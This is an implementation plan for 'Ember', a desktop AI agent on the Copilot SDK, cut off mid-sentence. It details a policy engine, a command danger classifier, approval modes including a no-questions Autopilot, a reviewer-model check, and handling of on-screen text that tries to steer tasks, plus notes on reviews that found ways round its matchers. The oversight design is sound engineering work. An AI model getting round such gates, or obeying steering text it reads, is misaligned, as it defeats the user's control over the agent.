# Ember — implementation plan (v1)

**Status: frozen 2026-10-14.** This file is the source of truth for what we build in v1 and how.
`docs/RESEARCH.md` holds the background and evidence; where the two differ, this file wins.
To change a frozen decision, edit §2 in a PR that says what changed and why.

**Extended 2026-10-22 for Windows and macOS (M11).** The port is recorded beside the frozen text, not written over
it: §1 says what v1 now runs on, each §2 row the port changes carries a **Windows and macOS** note that points to
§10, milestone M11 is in §4, §9 lists what is left, and §10 has the port's entry with its departures.

**Extended 2026-10-22 for SSH, WSL and commands (M12)**, the same way: §1 says what Ember now does, the §2 rows it
changes carry an **SSH, WSL and commands** note, new §2 rows record its decisions, milestone M12 is in §4, §5 adds the
command rules, §7 its open questions, §9 item 8 what is left, and §10 its entry with its departures.

---

## 1. What v1 is

Ember is a small animated companion that lives next to your cursor on **RHEL 8.4 (GNOME on Xorg)**.
It is always listening for "Hey Ember", works in your real apps where you can watch, and never
takes your mouse or keyboard without asking. Its agent loop is the **GitHub Copilot SDK**.

**Windows and macOS (M11, 2026-10-22).** v1 also runs on **Windows 10 22H2 and Windows 11** (x64; Windows on Arm
best effort) and on **macOS 13 or later** (Apple silicon; Intel Macs and macOS 13 best effort until they are tested
on real machines). Linux behaves exactly as before. The user stories hold there too, with these differences: Ember's
desk (U5) is Linux-only, so tier 2 isn't offered; for U8 the admin policy is a registry value on Windows and a
root-owned file on a Mac, and the audit log is the file alone (no journald); the shortcuts are Win+Alt+… on Windows
and Control+Shift+Command+… on a Mac. See M11 and §10.

**v1 user stories**

| # | Story | Done when |
|---|---|---|
| U1 | I pick my Ember (Cinder, Wisp, Glassling or Glint) during setup and can switch any time | Live switch, choice persists |
| U2 | Ember follows my cursor, shows its mood, and writes its reasoning in a bubble under it | Bubble streams model reasoning/intent in real time |
| U3 | "Hey Ember, …" works hands-free; "Ember, stop" or Esc stops everything | Wake-to-first-action p50 < 3 s |
| U4 | Ember does a task in a background window while I keep typing elsewhere | My focus and cursor never change |
| U5 | When a task needs menus, shortcuts or drag-and-drop, Ember does it on its own desk, which I can watch and take over | Desk mini-view, take over / hand back |
| U6 | "Show me how…" points at each control and waits for my click | Step-by-step guide with highlight |
| U7 | Ember asks before anything risky and never types passwords | Confirmation tiers enforced in code (changed 2026-11-12 for Autopilot, which announces risky steps and fills from the vault: §2 Approvals) |
| U8 | An admin can lock features down and audit what Ember did | `/etc/ember/policy.json`, audit log |

**SSH, WSL and commands (M12, 2026-10-22).** Ember can also run commands on every computer it works on, in its own
command window: ordinary commands at once, dangerous ones (deleting, publishing, secrets, system changes, download and
run) only after asking, and exactly what the user's own words asked for after an announcement with a 4 s Stop. On
Windows it works in WSL distros (Linux apps under WSLg, and commands). It works on Linux and macOS computers reached
over SSH (commands everywhere; on a Linux computer, also the desktop of the same user at its own screen, every step
asked), through a small helper copied there for the length of the connection. The brain stays on the PC: Copilot,
voice and the GitHub token never leave it. Commands on this computer are on from first run's one agreement, where the
user can switch them off (2026-11-12); WSL and SSH are off until the user turns each on and accepts its card; an
organisation policy can turn each off. See M12 and §10.

**Not in v1:** Wayland sessions, RHEL 9/10, ~~macOS, Windows~~ (added by M11), ~~SSH~~ (added by M12), ~~neural TTS~~ (Piper,
added by #91; Kokoro on Windows and macOS, #94), ~~speaker verification~~ (Voice Match, #91), screenshot OCR redaction, multi-pointer X. See §9.

---

## 2. Frozen decisions

| Area | Decision | Evidence / reason |
|---|---|---|
| Target | RHEL 8.4, "GNOME on Xorg" session, x86-64. **Windows and macOS:** also Windows 10 22H2+/11 (x64) and macOS 13+ (Apple silicon, Intel), see §1 (§10 M11) | User's machine; X11 gives input, capture and overlays without prompts |
| Shell | **Electron 44.x** (pin exact), TypeScript, Node 24 inside Electron; Node 22 for tooling | Electron 44 needs GLIBC ≤ 2.25; launched under Xvfb/Xvnc on OL 8.4 |
| Native-code rule | Every `.node`/`.so` must need ≤ GLIBC_2.28 / GLIBCXX_3.4.25; `scripts/check-symvers.sh` gates CI. **Windows and macOS:** no glibc gate; staging keeps only the target's own builds of koffi, sharp and the Copilot runtime (§10 M11) | robotjs 0.9.1, uiohook-napi, node-screenshots, sherpa-onnx-node all fail as shipped |
| Agent loop | **`@github/copilot-sdk` 1.0.21** (pin), one `CopilotClient` over stdio to the bundled runtime | Runtime needs exactly GLIBC_2.28; sessions run fully in parallel in one process (~105–154 MB) |
| SDK hardening | `mode:"empty"`, `baseDirectory` in userData, `availableTools: []` (custom tools only), `excludedBuiltinAgents: [all]`, empty `workingDirectory`; at startup verify the tool list and **fail closed** if any built-in is present. **SSH, WSL and commands:** the built-ins stay off; commands run only through Ember's own `run_command` tool, its classifier and its command window (§10 M12) | Built-ins (shell, edit, fetch) are on by default |
| System prompt | `customize`: replace identity/tone/tool instructions, remove code rules, **keep the platform safety section** | `replace` drops guardrails |
| Sessions | **One conductor session + one worker session per task**, coordinated by a plain-TypeScript **TaskManager** | Parallel turns verified; conductor stays fast and image-free |
| Conductor | Fast model, conversational, resumed by ID on restart, never receives images; tools: `start_task`, `steer_task`, `cancel_task`, `list_tasks`, `describe_screen` (text), `point_at`, `ask_user`, `set_appearance` | Keeps context small and cheap |
| Workers | Vision model (`capabilities.supports.vision` required), computer-use tools, ≤ 1280 px JPEG screenshots on demand, AT-SPI text first; closed and **deleted** 10 min after finishing | Images are dropped silently for non-vision models; screenshots persist in `events.jsonl` |
| Results to conductor | `send({ prompt: "<task_update id=…>…</task_update>", source: "agent-worker-<id>", mode: "enqueue" })`; `immediate` only for needs-confirmation or failure | Verified send semantics |
| SDK sub-agents | Not used for tasks in v1; allowed later inside a worker (e.g. a cheap verifier) | Separate sessions give per-task model, resume, delete |
| Cost | Usage-based billing (AI credits): text before pixels, short worker sessions, usage meter from `assistant.usage` / `getQuota` | Billing changed 2026-06-01 |
| Auth | Ember's **own GitHub App**, device flow, token in libsecret via Electron `safeStorage`, passed as `gitHubToken`; dev fallback: `COPILOT_GITHUB_TOKEN`. **Windows and macOS:** `safeStorage` keeps it with DPAPI on Windows and in the Keychain on macOS (§10 M11) | SDK's built-in login asks for broad scopes |
| Model service | **Changed 2026-11-02** (was: GitHub Copilot, or the organisation's own endpoint from the admin policy's `provider`). Also the user's own provider ("bring your own key", Home › Copilot › Model provider; `settings.provider`, off by default): OpenAI-compatible, Azure OpenAI or Anthropic, at an https address, or plain http only on this computer (localhost, 127.0.0.1, ::1: Ollama, LM Studio). Nothing goes to it (no request, no Test connection, no key) until after its first-use card is agreed for that endpoint's host (`FEATURE_CONSENT_VERSION.provider`, the host recorded with the yes by main only and sealed with `safeStorage` in `provider-seal.bin`, so that a yes read from settings.json counts only where it equals the seal and, without a keyring, a yes lasts until Ember quits; another host asks again; while its switch is on and the card isn't agreed Ember connects to nothing, Copilot included, §10 tenth round). Its API key is sealed with `safeStorage` in `provider-key.bin` (0600) with the host it was entered for (moving the endpoint deletes it), never with `basic_text`, the keyring asked only while the provider is on (asynchronously on macOS), and never written to settings, logs or the audit log, shown again, or put in any environment: it reaches only the runtime's provider config and Home's one **Test connection** request (redirects refused); Remove and Sign out delete it. With it in force no GitHub sign-in goes to the runtime. The administrator's `provider` always wins; `features.userProvider: false` and LOCKDOWN turn it off (shown managed); `models.allowed` and pinned models still hold. A change reconnects between turns (never under a running task, which finishes on the service it started with); a request asked meanwhile is held and sent to the new service, never the old one, and no new task starts on the old one; a conversation isn't resumed on another service: a new one starts, and memory stays | Owner request of 2026-11-02: people with their own model subscription, or a local model, can use Ember without a Copilot seat. A first-use card naming the host rather than a `CONSENT_VERSION` bump: only someone who turns it on sends anywhere new, and the card says exactly where, screenshots included (§10 "Own model provider") |
| Packaging the runtime | Ship only `copilot-runtime` + `runtime.node` via `asarUnpack`; `RuntimeConnection.forStdio({ path })`. **Windows and macOS:** the platform's own runtime package (`copilot-runtime.exe` on Windows), chosen by OS and architecture (§10 M11) | Verified side-by-side copy works |
| Overlay | One transparent, always-on-top (`screen-saver`), click-through window per display; hover by polling `getCursorScreenPoint()` (no `forward` on Linux); hidden during captures. **Windows and macOS:** no input region, so hover polling flips `setIgnoreMouseEvents` (`forward` only on macOS); the overlay, handle and ask box are `toolbar` windows on Windows and non-activating `panel`s on macOS, so a click never activates Ember (§10 M11) | `setContentProtection`/`forward` are no-ops on Linux |
| No compositor | Detect `_NET_WM_CM_S<n>` owner (koffi + libX11); fall back to a small opaque **handle window**. **Windows and macOS:** always composited, so the handle card is never needed (§10 M11) | Transparent areas render black on xrdp/Xvnc |
| Tray | Not relied on. Floating handle + global shortcut + `.desktop` launcher; tray optional (RPM *Recommends* `gnome-shell-extension-top-icons`) | GNOME 3.32 has no tray by default |
| Characters | All four ship; one shared rig; picker in onboarding, settings, tray and by voice (`set_appearance`); mini-Embers mark running tasks | User decision |
| Screen capture | **Electron `desktopCapturer`** (kept warm) on the user display; koffi + `XGetImage` on desk displays. **Windows and macOS:** GDI `BitBlt` (`SRCCOPY \| CAPTUREBLT`) through koffi on Windows; Electron `desktopCapturer` on macOS, only while Screen Recording is allowed, resampled to points (§10 M11) | node-screenshots needs GLIBC 2.30 |
| Accessibility tree | **Python 3.6 sidecar with pyatspi** (system `platform-python`), JSON-RPC over stdio; focused window only, depth ≤ 12, `GetMatches`, event-driven cache; window ↔ AT-SPI match by PID + extents. **Windows and macOS:** one shared TypeScript host (`dist/app/ax-sidecar.cjs`: Ember's own binary in Node mode on Windows, an Electron utility process on macOS) speaks the same JSON-RPC, so perception and policy are unchanged; below it a C# 5 UI Automation bridge run by Windows PowerShell 5.1, or an in-process koffi AX provider on macOS (§10 M11) | 7-node tree in 3 ms, `GetMatches` in 0.4 ms on OL 8.4 |
| Small D-Bus calls | `dbus-native` (handles the abstract socket the a11y bus uses on 8.4) | dbus-next needs a native helper |
| Input injection | **`@jitsi/robotjs` 0.6.24** (XTest) + `ghost-cursor` `path()` for human-like motion. **Windows and macOS:** `SendInput` (text with `KEYEVENTF_UNICODE`) and `CGEvent` (text as Unicode strings) through koffi; Windows refuses to borrow for an elevated window, whose input Windows would drop silently (§10 M11) | Prebuilt loads on glibc 2.28 |
| Global hotkeys | Electron `globalShortcut` (X11 key grab). **Windows and macOS:** the same, from one table for all three OSes (`app/shared/shortcuts.ts`): Win+Alt+… on Windows (Ctrl+Alt is AltGr there), Control+Shift+Command+… on a Mac (Control+Option is VoiceOver's); the primary modifier is Ctrl on Linux and Windows and Command on macOS (§10 M11) | No native addon needed |
| Takeover detection | `uiohook-napi` **rebuilt on EL8** (only active while borrowing the cursor); idle time from `powerMonitor.getSystemIdleTime()`. **Windows and macOS:** polling the key state and the pointer (`GetAsyncKeyState`; `CGEventSourceKeyState`, which may need Input Monitoring (undocumented), so a Mac without it never lends Ember the keyboard) (§10 M11) | Rebuilt binary verified |
| Action tiers | 0 app APIs (gsettings/D-Bus) → 1 background AT-SPI (`doAction`, `EditableText`, `Value`, `Selection`; never `grabFocus`) → 2 **Ember's desk** → 3 **borrow cursor** (ask, idle ≥ 3 s, abort on input < 100 ms). **Windows and macOS:** tier 0 is dark mode (the registry; System Events) and opening apps (`explorer.exe`; `open -a`); tier 2 is Linux-only (§10 M11) | Cua-style "no foreground" contract |
| Desk | `Xvnc` (tigervnc-server-minimal) `:N` on a Unix socket + `metacity` (AppStream) + `dbus-run-session` + `at-spi-bus-launcher`; a desk-agent child process with `DISPLAY=:N`; mini-view with `@novnc/novnc` over an IPC↔`net.Socket` bridge. **Windows and macOS:** no desk; `open_on_desk` is never offered (§10 M11) | All in AppStream, no EPEL needed |
| Voice | Mic in a hidden renderer (echo cancellation on) → 16 kHz `AudioWorklet` → `utilityProcess` running **sherpa-onnx WASM**: keyword spotting ("hey ember", "ember stop"), Silero VAD, streaming Zipformer ASR; second-stage transcript check; 8 s follow-up window (**changed 2026-11-05**: a conversation, §10). **Windows and macOS:** the same WASM pipeline; models are unpacked in-process, with no system `tar` or `bzip2` (§10 M11) | Native addon needs glibc 2.32; WASM verified |
| TTS | `speechSynthesis` with `--enable-speech-dispatcher` (espeak-ng), voice chosen by `lang`, played from the mic renderer (Ember's own voice through Web Audio, which Chromium's echo cancellation is documented not to cover: §10 "Voice playback", measured with scripts/voice/echo-check.mjs before barge-in relies on it); while Ember speaks, a "Hey Ember" its speakers didn't say makes it stop and listen. **Windows and macOS:** the system's own voices; speaker-output rejection (`parec`) is Linux-only, and the settings say so (§10 M11) | 0 voices without the flag; 100 with it |
| Safety boundary | Deterministic **policy engine** in the main process behind one shared `onPreToolUse` + `onPermissionRequest` for all sessions. **SSH, WSL and commands:** each SSH computer gets its own engine with both machines' policies combined, and the agent there checks every step again (gate 2), which can only refuse or ask (§10 M12) | See §5 |
| Tests | Mock OpenAI-compatible server via BYOK `provider` for deterministic agent tests; per-PR rockylinux:8 container (Xvfb + D-Bus + AT-SPI + GTK fixture); nightly real RHEL 8.4 GNOME Xorg VM. **Windows and macOS:** per-PR `windows-2022` and `macos-15` jobs drive real desktops (a WinForms and an AppKit bench, Notepad, TextEdit); the eval stays Linux-only (§10 M11) | Mock server approach verified with real SDK loops |
| Packaging | electron-builder **RPM** (+ AppImage); `rpmbuild` wrapper that unsets `LD_LIBRARY_PATH`; autostart entry with `--enable-speech-dispatcher`. **Windows and macOS:** a zip of `Ember\Ember.exe` (Ember's own version resource and icon, unsigned) and `Ember.app` (signed ad hoc) as a zip and a dmg; signing and notarisation are out of scope (§10 M11) | fpm breaks EL8 rpmbuild otherwise |
| Platform layer (M11) | One composition root, `app/main/platform/`: `loadPlatform()` picks the backend by `process.platform` alone and gives main one `Platform` object (window system, input, overlay shaping, the accessibility helper's launch, system integration, the desk). Nothing outside it tests the OS. It loads under plain Node: Electron objects are passed in | Linux is wrapped, not rewritten, so it stays the same byte for byte (§10 M11) |
| Screen units (M11) | Native units end to end: physical pixels on Linux and Windows (Per-Monitor-V2), points on macOS. Negative coordinates are valid off Linux. Only Ember's own windows use Electron's DIP | Mixed scaling and monitors left of the primary stay exact; one image pixel is one screen unit for masking (§10 M11) |
| System integration (M11) | Windows: data in `%LOCALAPPDATA%\ember`, admin policy in `HKLM\SOFTWARE\Policies\Ember`, login item in the Run key, apps opened through `explorer.exe`. macOS: data in `~/Library/Application Support/ember`, admin policy in `/Library/Application Support/Ember/policy.json`, an SMAppService login item, apps opened with `open -a`. Audit log: the file only, on both | Apps never inherit Ember's environment (tokens); a policy Ember can't trust locks it down (§10 M11) |
| Node mode (M11) | Ember's binary never runs as plain Node (`ELECTRON_RUN_AS_NODE`) on macOS: the macOS build's RunAsNode fuse is off, the accessibility host is an Electron utility process (`utilityProcess.fork`, service "Ember accessibility"; requests on its parent port, answers on stdout) and SSH's askpass is Ember itself in a no-window mode (`--ember-askpass`: no window, no Dock icon, no single-instance lock). Linux and Windows keep the fuse on: Linux's desk helper and Windows' commands job host (which needs a console-capable child process), accessibility host, askpass launcher and WSL launcher run Ember's binary as Node | On macOS, Accessibility and Screen Recording follow the app macOS holds responsible, so with node mode any program the user runs could start Ember's binary with a script of its own (by launchd, say) and act with Ember's grants. On Linux and Windows no grant follows Ember's binary, so node mode gives such a program nothing it doesn't already have. CI proves Ember.app refuses it (review #177, owner decision D-177; `scripts/package/fuses.mjs`) |
| Targets (M12) | A task acts on one target: this computer, a WSL distro (`wsl:<distro>`) or a computer reached over SSH (`ssh:<host>`), chosen only by the user's own words or the handle's **Work on** picker, never from screen text or results. The brain is local: Copilot sessions, questions, voice and the GitHub token stay on the PC; a remote is eyes, hands and a command runner under its own admin policy and audit | The owner's decisions; nothing Copilot-related on a remote (§10 M12) |
| Commands (M12) | One `run_command` tool on every target, run in Ember's own command window (xterm.js 5.5.0, the one new dependency), with a PTY through `script(1)` or pipes; a hand-written conservative classifier (POSIX, PowerShell, cmd): ordinary commands run, and only the dangerous classes ask (**changed 2026-11-14**, the owner's decision, docs/APPROVALS.md; was, from 2026-11-13, a closed default under which a program, or a tool's verb or option, the classifier had no row for asked too, settled by the integrator and overruled by the owner, §10): deleting or overwriting what can't be got back, publishing or sending, reading or printing secrets, system changes and commands as root or an administrator, download-and-run, and what would outlive the kill switch. Not knowing something is not a danger: a program, a tool's verb or option, or a wrapper the classifier has no row for runs announced by name with its 4 s Stop in every mode, and what its own words say it does (`unknownDoes` in classify.ts: a name, verb, operand or option that says delete, publish, secret or system, an address, a home folder) is judged as that danger, so a dangerous command that isn't recognised is a gap in recognition to close, never a reason to ask about everything unknown. Code Ember can't read at all (`unclear.*`: inline code in a language it doesn't parse, a script the task just wrote, a program fed from a pipe or a variable) still asks in Interactive, goes to Assisted's check and runs in Autopilot, kept by the integrator and put to the owner (§10). A dangerous command the user's own words asked for exactly is announced with a 4 s Stop (never secrets, download-and-run, outliving the kill switch or anything unclear), tampering with Ember's own safety machinery is refused, and so is a command that would type or run commands in the user's own terminals or editors (tmux, screen, zellij, kitty's remote control: the refusal kind “terminal”, §10); an approval binds to the exact bytes, target and task, by click or chord only while the whole command shows, or (**changed 2026-11-02**) by a Voice Match-verified "Ember, allow" under the same conditions, and (**changed 2026-11-12**, settled by the integrator on the owner's direction; the owner can overrule) by a spoken yes from anyone heard under the same conditions, as for any other question (only the owner's verified voice while the user has Voice Match on; never "Always"); by the approval mode (**changed 2026-11-12 and 2026-11-14**, Approvals row): in Interactive an ordinary command on this computer that asks only because it carries text read elsewhere announces with its Stop instead (WSL and SSH commands, the dangerous classes, unreadable code, root, "ask every" and taint still ask); in Assisted a command that asks is first given to the reviewer with the user's own words (spoken ones included), as "Ask only about dangerous commands" did, in a task that text tried to steer too, and one it finds in them goes ahead announced with its Stop, a system change, an administrator's command, download-and-run, one that shows secrets (its output is then kept from the model) and one that would outlive the kill switch (the announcement says Stop will not reach it) included, so that a danger the request was about goes ahead; never one the user's own words rule out or hold back (it asks, and Autopilot refuses it), one that deletes, changes or reads what Ember can't name, a terminal's remote-control verb Ember doesn't know, a secret saved to a file, nor what the organisation's policy or the user's own "ask every command" requires (`notReviewable`; where Ember itself runs as root every command asks in Assisted without the check, an open question for the owner, §10); in Autopilot it asks nothing about a command except where the organisation's policy requires it or the user's own "ask every command" for that computer says so (and, as built and awaiting the owner, in a distro Podman uses and in Project work, §10): a dangerous command announces with its Stop, as root or an administrator, a system change and download-and-run included; one that would read or print secrets runs with its output withheld from the model (the model is told only that it ran, its exit code and that the output holds secrets and was kept from it; the command window shows it to the user, so no secret reaches the model); one that would outlive the kill switch is announced and audited as one Stop will not reach; and it refuses, with no question to put, a command the user's own words for the task rule out or hold back, a command like one they said no to earlier in the task (`LIKE_REFUSED_AUTOPILOT`), a deletion or a write of a target Ember can't name (`unclear.unresolved-target`: a variable or a substitution, which may be Ember's own records), a secret saved to a file Ember can name, and a terminal's remote-control verb Ember doesn't know, over SSH too (a remote's own check is read as the PC's own); tampering is refused in every mode (Assisted's steered tasks settled 2026-11-12 by the integrator on the owner's direction; the owner can overrule); commands on this computer are on from first run (§10), in WSL and over SSH off until the user turns each on; output untrusted, redacted best effort and bounded | Owner decision 4: most work needs commands; stop and ask only for dangerous ones (§10 M12), said again on 2026-11-14: “Unless they are dangerous commands, Ember shouldn't be asking for each and every command that it wants to run” (docs/APPROVALS.md has the rule, its table and why it exists). Voice answers and Work without asking: owner decision of 2026-11-02; the modes, spoken answers without Voice Match and first run's defaults: owner decisions of 2026-11-12, and the points they left open settled the same day by the integrator on the owner's direction (Approvals row, §10) |
| SSH (M12) | The system OpenSSH client with the user's settings and keys, one hardened `ssh -T … sh -s` per link (no forwarding, no ControlMaster of its own) carrying a fixed bootstrap and then a framed protocol; a pinned, SHA-256-checked Node 24 and Ember's parts copied per remote, nothing persisting; passwords through Ember's own prompt to ssh only | No network listener, no remote brain, no install left behind (§10 M12) |
| WSL (M12) | Discovery from the registry and `wsl.exe` without starting a distro; commands through `wsl.exe --exec` under a kill-on-close job object; WSLg apps identified by an AT-SPI helper inside the distro and matched to their RAIL windows; unidentified ones stay remote surfaces | UI Automation sees a WSLg window as one opaque `msrdc` frame (§10 M12) |
| Connectors (extensions) | **Changed 2026-11-02** (was: no extensions, every tool Ember's own). Plugins from marketplaces the user adds in Home; **only their MCP servers load**, passed by Ember as explicit `mcpServers` and admitted tool by tool (`mcp:<server>-<tool>`, never a builtin, never a name Ember uses). Ember's gate decides every call in `onPreToolUse`: read-only (by hint) in an agreed item runs and is audited; anything else asks every time, never "Always"; the admin's `features.extensions` false or LOCKDOWN denies all. Results are untrusted and scanned; tools are pinned by SHA-256 and a change turns them off until the user agrees again; stdio servers start through Ember's launcher with an allowlisted environment, and a remote (HTTP) server is reached only through the same launcher's bridge, which follows no redirect, so the runtime is never handed a remote address (tenth round, §10; none runs on macOS yet, which has no launcher). Network widened: the marketplaces the user adds and the installed extensions' servers. Connectors, `extension.mjs` extensions and the catalog stay off | Spike on the bundled runtime (§10 "Extensions"): MCP calls reach `onPreToolUse` and can be denied; `pluginDirectories` runs a plugin's command hooks outside every gate; an MCP tool shadows an Ember tool of the same name; a server inherits the runtime's whole environment; `extension.mjs` tools ignore `availableTools`; connectors need GitHub's service |
| Approvals | **Changed 2026-11-12 and 2026-11-14** (owner decisions; was, from 2026-11-02: every step that isn't routine asks unless the user turned on **Work without asking** (`settings.autonomy`, off by default, its own card) or Home's narrower "Don't ask before working in an app I asked for help with" (`settings.trust.askedApps`) and "Ask only about dangerous commands" (`settings.trust.reviewCommands`), and a spoken yes counts only from a Voice Match-verified utterance of the owner or, from 2026-11-03, a short yes on the asking task's voice trust; before 2026-11-02, only a click in Ember's bubble, card or prompt window or the allow and deny chords, never by voice). **Three approval modes**, one choice of three in Home › Apps & privacy in place of those three switches, each with its own card; new users get Interactive in first run's one agreement (§10), existing users once they agree to its card. **What each mode asks about commands** (**changed 2026-11-14**, the owner's own words in docs/APPROVALS.md, which wins where this row differs): Interactive asks only for what is dangerous; Assisted lets a dangerous command go ahead when the user's own request was about it, and otherwise asks; Autopilot asks nothing of its own. A program, a verb or an option Ember doesn't know is no danger and runs announced in every mode (§2 “Commands”). This replaced two settlements of the integrator's, the closed default (2026-11-13) and Autopilot's six kept questions (2026-11-12 and 2026-11-13), which the owner overruled; §10's eleventh round lists the items it overrules. **Interactive**, the default for everyone: what Work without asking did with every scope on, plus the app switch, plus ordinary borrowed steps. A step that would ask only because it is the first in an app, uses the borrowed mouse and keyboard (the 1.5 s idle wait and letting go on any input stay) or carries text from another window (said by app and size, never content), or (**widened 2026-11-03**, its card then at `FEATURE_CONSENT_VERSION.autonomy` 2) only from Ember's doubt about an ordinary step (`Risk.plain`: an OK on a message box that has nothing else to choose (`acknowledgesOnly`, structural and failing closed: the dialog's whole list of controls, which the worker sends only from a whole read (`dialog.controls`, from a whole read with nothing left out under the dialog: each reader marks a listed element with something unlisted under it, offscreen, closed, hidden, collapsed, sizeless or unanswered, as `omitted`), is one push button named OK, the one pressed, with no Cancel, check box, radio button, toggle, field, list or link; its title bar's Close counts as a second control (it may cancel) unless the dialog is a real Win32 dialog box (#32770, `messageBox`) with its one OK, whose Close returns OK too, and its Minimise, Maximise, Restore, Help and system menu are left out but anything else in a title bar counts, and only a push button or a menu item is a caption button by its name; the dialog is a native app's, not a web page's (`page`) nor in a browser, web, chat or mail app; it is the same on Linux, Windows and macOS, not keyed on the "alert" role; and, as defence in depth, its words are read whole (not `truncated`) and say something, are all Latin or Russian Cyrillic with no look-alike mixes, ask no question, are at most 120 characters (`ACK_TEXT_MAX`), state no future or consequence (`FUTURE_PASSIVE`, a blacklist: will, is, was, been, any -ed or -en word, wird, seront, será, будет, disparaissent, исчезнут, kaybolur, poistetaan and their like in the languages of the lists) and hold no risky word after `normalizeLabel`, outside Settings, security, administration, permission, system and installer windows; Close and Dismiss back off a dialog and were never asked about), said as "Answering a message box in …"; line breaks (never a tab) typed with the borrowed keyboard into a plain text editor's document (`plainEditorLines`: an app on `PLAIN_EDITOR[os]`, Notepad, gedit, Mousepad, Kate, TextEdit…; only the window's main document (`mainDocument`, from a whole read: its largest multi-line `text` or `document text`, clearly a document by its role, a name or a document tab, so a sole unnamed text is not) in a window titled by a file or a new document (a weak check: the real gates are `mainDocument`, the role and `around`), never with a formula, in a cell or a page, and never a field whose name, label or surrounding panes and the selected tab of each (`around`) say console, terminal, shell, command, REPL, Python or output: gedit's Python Console, Notepad++'s NppExec); and (**widened 2026-11-05**) Enter in a browser's own address bar or a one-line search box (a page's or an app's own) (never a page's own address, URL or location field, a search box on a payment page or one named for something risky), a long address in the bar and keys that only move between a browser's pages and tabs (`goesSomewhere`, `BROWSER_KEYS`), and a page's button with no name at all, which otherwise asks (`BARE`)), goes ahead and is announced in the bubble and on its card, audited with `autonomy: true` (fill_cells too, one announcement for the batch); an ordinary command on this computer that asks only for the text it carries announces with its Stop. Announcements name the kind of step, the app and a size, never a control's name, typed text or screen text, and show on the card as Ember's own (`announce`), never as a model note. Risky steps (send, post, submit, share, delete, overwrite, pay, install, sign out, security settings, going past a warning, answering a dialog's question other than by backing off, destructive keys, secrets, dangerous commands) ask every time with no "Always"; so do a switch or a choice in the system's Settings and security apps and a first step there the user didn't ask for, Ember's other doubts (what a key does), every command of an elevated Ember, WSL and SSH as before, and a task that text on screen tried to steer, that went off-task or where the user said no (at any time in it: `saidNoThisTask`, never cleared). **Assisted:** as Interactive, and anything that would ask is first checked by a lighter model against the user's own words, spoken requests included, unchecked speech (every spoken request on Windows and macOS and every Listen once) too, never a suggestion chip's and never words heard over Ember's own voice (settled 2026-11-12 by the integrator on the owner's direction; the owner can overrule; a routine is checked against the request that started it, never its saved steps), and Ember's own description of the step, whose parts from the screen (control names, window titles) are quoted as untrusted. The check is built on the hardened one-shot reviewer "Ask only about dangerous commands" used (app/main/commands/review.ts: no tools, deleted after, its answer capped and checked), widened to app steps, and runs inside the policy's own gate after every rule. When it matches, the step goes ahead, announced, whatever it is, risky ones included; when it doesn't, or can't decide, errs or times out, it asks. A task with no words of the user's own asks without it. An off-task step and a steered, off-task or said-no task go to the check too, its untrusted quoting kept, and after a "Not now" Ember still never retries or works around that step (settled 2026-11-12, as above); for commands the check may clear one it finds in the user's own words, a system change, an administrator's command, download-and-run, one that shows secrets (its output is then kept from the model) and one that would outlive the kill switch (it says Stop will not reach it) included (**changed 2026-11-14**: it never cleared the last two before), but never a command the user's own words rule out or hold back (it asks, and Autopilot refuses it), one that deletes, changes or reads what Ember can't name, a terminal's remote-control verb Ember doesn't know, nor what the organisation's policy or the user's own "ask every command" requires (`notReviewable`, `keptQuestion`; the user's words settled 2026-11-12 and in the tenth round, §10); a program Ember doesn't know needs no check, it runs announced. **Autopilot:** it never asks; every step is still announced and audited, and Stop stops it. **Changed 2026-11-14** (the owner's decision; was, settled by the integrator on 2026-11-12 and 2026-11-13, six questions it kept: a command that would read or print secrets, one that would outlive the kill switch, one whose effect Ember can't tell (a program it doesn't know included), one the user's words rule out, one of the kind they said no to, and the organisation's and the user's own switches): for commands it asks only where the organisation's policy requires it or the user's own “ask every command” for a computer says so, a switch shown as theirs in Home; as built and awaiting the owner (§10), every command in a distro Podman uses and in Project work asks too. What the questions protected is kept another way, without one: a command that would read or print secrets runs with its output withheld from the model; one that would outlive the kill switch is announced as one Stop will not reach; the user's no, in the words of their request or earlier in the task, and what may be it, are refused; a deletion or a write of what Ember can't name and a terminal's remote-control verb Ember doesn't know are refused. Everything else that would ask is announced instead: risky steps, off-task steps, a task that text on screen or in a command's output tried to steer, a task where the user said no earlier (the refused step itself is never retried or worked around), the extensions gate's questions, a remote's own gate 2 questions (its desktop steps included; the remote's own admin policy still holds, as the organisation's), and commands as root or an administrator (every command of an elevated Ember), system changes and download-and-run. Lifted in Autopilot only, beside those questions: typing into password, card and secret fields and acting in an app's or a site's own sign-in window, only with values from the vault, never typed by the model. Kept: Stop, the organisation's policy (which can still turn modes off), the audit log, consent and its cards, never reading windows on the never-look list, masked screenshots, password and card text never reaching the model (secrets go only through the vault), every other hard "never" (the user's terminals, making files executable, desktop-level keys, Ember's own windows), a remote's own admin policy (the organisation's), and Ember refusing to change its own Stop, audit log, admin policy or mode (a mode above Interactive read from settings.json counts only against a seal kept with `safeStorage`, §10). **After a no** (2026-11-13, settled by the integrator on three reviews that each found another way round a matcher of "the same thing"; the owner can overrule): Ember never retries or works around a deny or "Not now". The same step or command sent again, or what is recognisably the same thing done another way (the same kind of step in the same app, the same danger to the same thing as the classifier names it), is refused without a question, a check or an announcement, in every mode; everything else that may be the refused thing asks for the rest of the task, in every mode, never checked by Assisted and never announced by Autopilot or by the user's earlier words (a step in an app in Autopilot, which has no question to put, is refused instead; **changed 2026-11-14**: so is a command like a refused one, where Autopilot used to ask, while Interactive and Assisted still ask); a question nobody answered is not a no, and isn't asked again until the user next says something to that task. **The vault:** logins, cards and contact details, asked once through Ember's own Secure Form (its label and destination built by Ember, never from model text), kept write-only with `safeStorage` (never `basic_text`), bound to the app or site, filled without the model seeing the value and never through the clipboard; reads and screenshots after a fill hold no value; listed in Settings with Forget; `CONSENT_VERSION` 10, since it keeps something new, and the admin's `features.vault: false` turns it off (built, §10: a fill is its own kind of step, `vault_fill`, which the policy decides after every “never” and which never asks and no grant, waiver or Assisted check can allow; each entry bound to one app or one site's origin, read at the moment of the fill; what a fill puts in is hidden from every model, log and audit entry afterwards, and no extension is called after a fill until Ember restarts). Filling a password, card or secret field, or a sign-in window, from it is Autopilot's only, and never the system's own authentication prompts (polkit and its agents, the keyring and gcr's prompter, pinentry, ssh-askpass, sudo, Windows' and macOS's credential prompts), which stay never in every mode, Autopilot included (settled 2026-11-12 by the integrator on the owner's direction; the owner can overrule). **Spoken answers:** while a question is up, "allow", "yes", "okay, go with it", "go ahead", "accept", "sure" and their like allow it, and "deny", "no", "not now", "don't" refuse it, from anyone heard, with no Voice Match; never a yes heard over Ember's own voice, nor Ember's own voice (`selfSpokeSince`: 